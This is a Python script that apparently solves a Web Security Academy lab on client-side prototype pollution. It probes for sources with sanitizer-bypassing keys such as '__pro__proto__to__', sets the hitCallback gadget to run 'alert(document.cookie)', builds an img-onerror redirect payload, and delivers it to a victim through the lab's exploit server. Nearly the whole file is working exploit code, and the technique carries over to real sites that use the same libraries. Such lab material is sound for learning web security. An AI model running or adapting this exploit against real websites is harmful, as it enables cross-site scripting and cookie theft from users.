# python prototype_pollution_solution_4.py -t https://0ad7003e048a74fa81de71dd009100a8.web-security-academy.net/ -es https://exploit-0a030029044674ef81d87029013c00cd.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import argparse
import urllib.parse


class PrototypePollutionExploit:
    def __init__(self, target_url, exploit_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.exploit_server = exploit_server.rstrip('/')
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=True
        )

    def discover_sources(self):
        patterns = [
            "__pro__proto__to__[test_prop]=test",
            "constrconstructoructor[protoprototypetype][test_prop]=test",
            "__proto__[test_prop]=test",
            "constructor[prototype][test_prop]=test",
        ]
        return [p for p in patterns if self.session.get(f"{self.url}/?{p}").status_code == 200]

    def build_payload_url(self, gadget_value="alert(document.cookie)"):
        encoded_value = urllib.parse.quote(gadget_value, safe="")
        return f"{self.url}/?__pro__proto__to__[hitCallback]={encoded_value}"

    def build_constructor_payload_url(self, gadget_value="alert(document.cookie)"):
        encoded_value = urllib.parse.quote(gadget_value, safe="")
        return (
            f"{self.url}/?constrconstructoructor[protoprototypetype][hitCallback]="
            f"{encoded_value}"
        )

    def trigger(self, gadget_value="alert(document.cookie)"):
        url = self.build_payload_url(gadget_value)
        res = self.session.get(url)
        return res, url

    def trigger_hash(self, gadget_value="alert(document.cookie)"):
        encoded_value = urllib.parse.quote(gadget_value, safe="")
        hash_url = f"{self.url}/#__proto__[hitCallback]={encoded_value}"
        res = self.session.get(hash_url)
        return res, hash_url

    def build_html_payload(self, gadget_value="alert(document.cookie)"):
        target = self.url
        encoded = urllib.parse.quote(gadget_value, safe="")
        return (
            '<img src=x onerror="'
            f"location='{target}/#__proto__[hitCallback]={encoded}'"
            '">'
        )

    def action_payload_exploit_server(self, payload, form_action="DELIVER_TO_VICTIM", follow_redirects=False):
        url = f"{self.exploit_server}/"
        data = {
            "urlIsHttps": "on",
            "responseFile": "/exploit",
            "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8",
            "responseBody": payload,
            "formAction": form_action,
        }
        response = self.session.post(
            url=url, data=data, follow_redirects=follow_redirects
        )
        return response

    def check_exploit_log(self):
        resp = self.session.get(f"{self.exploit_server}/log")
        return "GET /exploit/ HTTP" in resp.text

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: Client-side prototype pollution in third-party libraries")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Exploit server URL (e.g. http://exploit-xxx.exploit-server.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(
        args.target, args.exploit_server, args.proxy
    )

    print("\n[*] STEP 1: Discover prototype pollution sources (bypass sanitizeKey)")
    sources = exploit.discover_sources()
    print(f"[*] Sources: {len(sources)}")
    for s in sources:
        print(f"    [+] {s}")

    print("\n[*] STEP 2: Build payload URL (source: __pro__proto__to__, gadget: hitCallback)")
    res, url = exploit.trigger()
    print(f"[*] Exploit URL: {url} → {res.status_code}")

    print("\n[*] STEP 3: Alternative payload via constructor")
    alt_url = exploit.build_constructor_payload_url()
    print(f"[*] Alternative URL: {alt_url}")

    print("\n[*] STEP 4: Trigger via hash (store.js hashchange → $.bbq.getState → $.deparam)")
    res_hash, hash_url = exploit.trigger_hash()
    print(f"[*] Hash URL: {hash_url} → {res_hash.status_code}")

    print("\n[*] STEP 5: Build HTML payload dynamically from target URL")
    payload = exploit.build_html_payload()
    print(f"[*] Payload: {payload}")

    print("\n[*] STEP 6: Upload exploit payload and deliver to victim (formAction=DELIVER_TO_VICTIM)")
    resp = exploit.action_payload_exploit_server(payload, follow_redirects=True)
    print(f"[*] Exploit server POST → {resp.status_code}")

    print("\n[*] STEP 7: Check exploit server log (victim accessed /exploit/)")
    if exploit.check_exploit_log():
        print("[+] Victim accessed /exploit/ — payload delivered")
    else:
        print("[!] Victim has not accessed /exploit/ yet")

    print("\n[*] STEP 8: Check lab status")
    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] check_solved() failed — likely no session cookie (expected)")
        print(f"    Target hash URL: {hash_url}")
        print(f"    Exploit server: {exploit.exploit_server}/exploit")


if __name__ == "__main__":
    main()